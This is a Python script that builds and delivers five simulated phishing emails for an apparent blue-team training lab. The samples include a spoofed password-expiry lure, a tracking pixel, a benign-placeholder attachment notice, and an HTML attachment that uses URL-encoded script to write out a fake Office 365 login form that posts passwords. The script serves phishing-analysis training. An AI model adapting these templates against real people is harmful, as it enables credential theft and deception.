import os
import time
import base64
import smtplib
import hashlib
from urllib.parse import quote
from email.message import EmailMessage
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders

EVIDENCE_DIR = "/evidence"
os.makedirs(EVIDENCE_DIR, exist_ok=True)


def save_and_send(filename, raw_bytes):
    path = os.path.join(EVIDENCE_DIR, filename)
    with open(path, "wb") as f:
        f.write(raw_bytes)
    print(f"[+] Wrote {path} ({len(raw_bytes)} bytes)", flush=True)
    for attempt in range(10):
        try:
            with smtplib.SMTP("mailpit", 1025, timeout=5) as s:
                s.sendmail("lab-sender@sim.local", ["lily.smith@cerulean.local"], raw_bytes)
            print(f"[+] Delivered {filename} to Mailpit", flush=True)
            return
        except Exception as e:
            time.sleep(1.5)
    print(f"[!] Could not deliver {filename} to Mailpit (files still saved in /evidence)", flush=True)


def build_email_1_recon():
    msg = MIMEMultipart("alternative")
    msg["From"] = "Account Audit <audit-check@promo-metrics.invalid>"
    msg["To"] = "lily.smith@cerulean.local"
    msg["Subject"] = "Quick confirmation needed ASAP"
    msg["Date"] = "Mon, 09 Nov 2026 09:14:22 +0000"
    msg["Message-ID"] = "<recon-001@promo-metrics.invalid>"
    msg["X-Sender-IP"] = "198.51.100.44"
    msg["Received"] = "from mail.promo-metrics.invalid ([198.51.100.44]) by mx1.cerulean.local with ESMTP; Mon, 09 Nov 2026 09:14:22 +0000"
    html = """<html><body>
<p>Hi Lily,</p>
<p>Are you still the right point of contact for Q4 vendor onboarding? Please reply ASAP.</p>
<img src="http://localhost:8888/pixel/track.gif?u=lily.smith" width="1" height="1" style="display:none;" />
</body></html>"""
    msg.attach(MIMEText(html, "html", "utf-8"))
    return msg.as_bytes()


def build_email_2_cred_harvester():
    # Spoofed From + Attacker Reply-To + Base64 HTML body + shortened URL
    html = """<html><body style="font-family:Arial,sans-serif;">
<table style="border:1px solid #d9534f;padding:16px;">
  <tr><td><h2 style="color:#d9534f;">URGENT: Corporate Mailbox Suspension Notice</h2></td></tr>
  <tr><td>Dear Lily Smith,<br><br>
  Multiple failed sign-ins were detected on your account. You must verify your password within <b>2 hours</b> or access will be revoked.<br><br>
  <a href="http://localhost:8888/r/3xAmPlE" style="background:#0078d4;color:#fff;padding:10px 18px;text-decoration:none;">Verify Account Immediately</a>
  <br><br>IT Helpdesk Security Team</td></tr>
</table></body></html>"""
    b64_html = base64.b64encode(html.encode("utf-8")).decode("ascii")
    raw = (
        "Received: from mta-relay09.rogue-mail-host.invalid ([203.0.113.77])\r\n"
        "        by mx1.cerulean.local with ESMTP id 99812A; Tue, 10 Nov 2026 14:22:08 +0000\r\n"
        "Authentication-Results: mx1.cerulean.local; spf=fail (sender IP is 203.0.113.77)\r\n"
        "        smtp.mailfrom=bounce@rogue-mail-host.invalid; dkim=none; dmarc=fail action=none header.from=cerulean.local\r\n"
        "X-Originating-IP: 203.0.113.77\r\n"
        "From: \"IT ServiceDesk\" <servicedesk@cerulean.local>\r\n"
        "Reply-To: helpdesk-recovery88@freemail-drop.invalid\r\n"
        "Return-Path: <bounce@rogue-mail-host.invalid>\r\n"
        "To: lily.smith@cerulean.local\r\n"
        "Subject: [ACTION REQUIRED] Password Expiration Warning #4821\r\n"
        "Date: Tue, 10 Nov 2026 14:22:05 +0000\r\n"
        "Message-ID: <harv-002@rogue-mail-host.invalid>\r\n"
        "MIME-Version: 1.0\r\n"
        "Content-Type: text/html; charset=\"utf-8\"\r\n"
        "Content-Transfer-Encoding: base64\r\n\r\n"
        + b64_html
        + "\r\n"
    )
    return raw.encode("utf-8")


def build_email_3_html_attachment():
    # Safe local HTML credential harvester attachment with URL-encoded payload (mirrors BTL1 Lab 3!)
    inner_html = """<!doctype html>
<html><head><title>Office 365 Secure Document Portal</title></head>
<body style="font-family:sans-serif;max-width:420px;margin:40px auto;border:1px solid #888;padding:20px;">
  <h3>Microsoft 365 Protected Invoice Preview (SAFE LAB ATTACHMENT)</h3>
  <p>Signed in as: <b>lily.smith@cerulean.local</b></p>
  <form method="POST" action="http://localhost:8888/hgasdf/off.php">
    <input type="hidden" name="email" value="lily.smith@cerulean.local">
    <input type="password" name="passwd" placeholder="Enter your email password"><br><br>
    <button type="submit">Unlock Invoice PDF</button>
  </form>
</body></html>"""
    encoded_js = quote(inner_html)
    wrapper_html = f"""<!doctype html>
<html><head><meta charset="utf-8"><title>Q4_Invoice_Preview</title></head>
<body>
<script>
// Obfuscated credential harvester (Decode with CyberChef -> URL Decode!)
document.write(unescape("{encoded_js}"));
</script>
</body></html>"""
    att_bytes = wrapper_html.encode("utf-8")
    att_path = os.path.join(EVIDENCE_DIR, "Q4_Invoice_Review.html")
    with open(att_path, "wb") as af:
        af.write(att_bytes)
    print(f"[+] Extracted copy of HTML attachment -> {att_path} (SHA256={hashlib.sha256(att_bytes).hexdigest()})", flush=True)

    msg = MIMEMultipart()
    msg["Received"] = "from mail-out04.cloud-relay-sim.invalid ([198.51.100.91]) by mx1.cerulean.local; Wed, 11 Nov 2026 11:05:41 +0000"
    msg["X-Sender-IP"] = "198.51.100.91"
    msg["From"] = "Billing Portal <billing@voicemail-docs.invalid>"
    msg["To"] = "lily.smith@cerulean.local"
    msg["Subject"] = "Secured Q4 Vendor Invoice #INV-90842"
    msg["Date"] = "Wed, 11 Nov 2026 11:05:38 +0000"
    msg["Message-ID"] = "<att-003@voicemail-docs.invalid>"
    msg.attach(MIMEText("Please open the attached secured HTML document and sign in with your corporate credentials to view Invoice #INV-90842.", "plain"))

    part = MIMEBase("text", "html")
    part.set_payload(att_bytes)
    encoders.encode_base64(part)
    part.add_header("Content-Disposition", 'attachment; filename="Q4_Invoice_Review.html"')
    msg.attach(part)
    return msg.as_bytes()


def build_email_4_gateway_stripped():
    # Gateway-stripped malicious double-extension payload + reassigned IP requiring Received header pivot (mirrors BTL1 Lab 4!)
    fake_payload = b"SIMULATED_BENIGN_LAB_PAYLOAD_FOR_HASHING_ONLY_NOT_MALWARE"
    sha256_val = hashlib.sha256(fake_payload).hexdigest()
    notice = (
        "=========================================================\n"
        "EMAIL GATEWAY SECURITY NOTICE\n"
        "A malicious executable attachment was stripped by EOP.\n"
        "Original Filename : Tax_Refund_Receipt_2026.pdf.exe\n"
        f"Original SHA256   : {sha256_val}\n"
        "Action Taken      : Quarantined\n"
        "=========================================================\n"
    ).encode("utf-8")

    msg = MIMEMultipart()
    msg["Received"] = "from smtp-uk-node12.tax-refund-alert.invalid ([203.0.113.199]) by mx1.cerulean.local with ESMTPS; Thu, 12 Nov 2026 16:40:12 +0000"
    msg["Authentication-Results"] = "mx1.cerulean.local; spf=none smtp.mailfrom=refunds@tax-refund-alert.invalid; dkim=none; dmarc=none"
    msg["X-Sender-IP"] = "203.0.113.199"
    msg["From"] = "\"HMRC Tax Office\" <refunds@tax-refund-alert.invalid>"
    msg["To"] = "lily.smith@cerulean.local"
    msg["Subject"] = "Tax Refund Eligible - Reference UK-88412"
    msg["Date"] = "Thu, 12 Nov 2026 16:40:09 +0000"
    msg["Message-ID"] = "<mal-004@tax-refund-alert.invalid>"
    msg.attach(MIMEText("You are eligible for a tax refund of 412.50 GBP. Open the attached receipt immediately to claim.", "plain"))

    part = MIMEBase("text", "plain")
    part.set_payload(notice)
    encoders.encode_base64(part)
    part.add_header("Content-Disposition", 'attachment; filename="MALICIOUS_ATTACHMENT_REMOVED.txt"')
    msg.attach(part)
    return msg.as_bytes()


def build_email_5_false_positive():
    msg = EmailMessage()
    msg["Received"] = "from mail.cerulean.local ([10.10.1.25]) by mx1.cerulean.local with ESMTPS; Fri, 13 Nov 2026 08:30:00 +0000"
    msg["Authentication-Results"] = "mx1.cerulean.local; spf=pass; dkim=pass header.d=cerulean.local; dmarc=pass"
    msg["From"] = "Internal HR Communications <hr-news@cerulean.local>"
    msg["To"] = "all-staff@cerulean.local"
    msg["Subject"] = "Reminder: Annual Benefits Enrollment Window Closes Friday"
    msg["Date"] = "Fri, 13 Nov 2026 08:29:55 +0000"
    msg["Message-ID"] = "<fp-005@cerulean.local>"
    msg.set_content(
        "Hello Team,\n\n"
        "Just a friendly reminder to review your annual health benefits inside our internal HR portal before 5 PM Friday.\n"
        "No password entry via email link is required — please navigate directly via your corporate bookmark.\n\n"
        "Best regards,\nCerulean HR Team"
    )
    return msg.as_bytes()


def main():
    emails = [
        ("01_recon_tracking_pixel.eml", build_email_1_recon()),
        ("02_credential_harvester_spoofed.eml", build_email_2_cred_harvester()),
        ("03_malicious_html_attachment.eml", build_email_3_html_attachment()),
        ("04_gateway_stripped_double_ext.eml", build_email_4_gateway_stripped()),
        ("05_legitimate_false_positive.eml", build_email_5_false_positive()),
    ]
    for fname, raw in emails:
        save_and_send(fname, raw)
    print("[+] All 5 BTL1 Phishing Lab emails generated and loaded!", flush=True)


if __name__ == "__main__":
    main()
